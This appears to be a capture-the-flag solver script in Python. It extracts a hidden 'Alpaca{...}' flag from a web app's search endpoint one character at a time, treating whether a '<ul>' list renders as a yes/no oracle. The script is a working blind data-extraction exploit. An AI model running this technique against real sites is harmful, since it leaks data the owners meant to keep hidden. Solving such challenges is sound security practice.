import sys, urllib.request, urllib.parse, string
base = sys.argv[1].rstrip("/")
def hit(q):
    h = urllib.request.urlopen(base + "/?" + urllib.parse.urlencode({"q": q})).read().decode()
    return "<ul>" in h   # <ul> rendered only when some post (the hidden Flag) matched
known = "Alpaca{"
chars = string.ascii_letters + string.digits + "_"
while not known.endswith("}"):
    for c in chars + "}":
        if hit(known + c):
            known += c; break
    else:
        sys.exit("fail at " + known)
print(known)
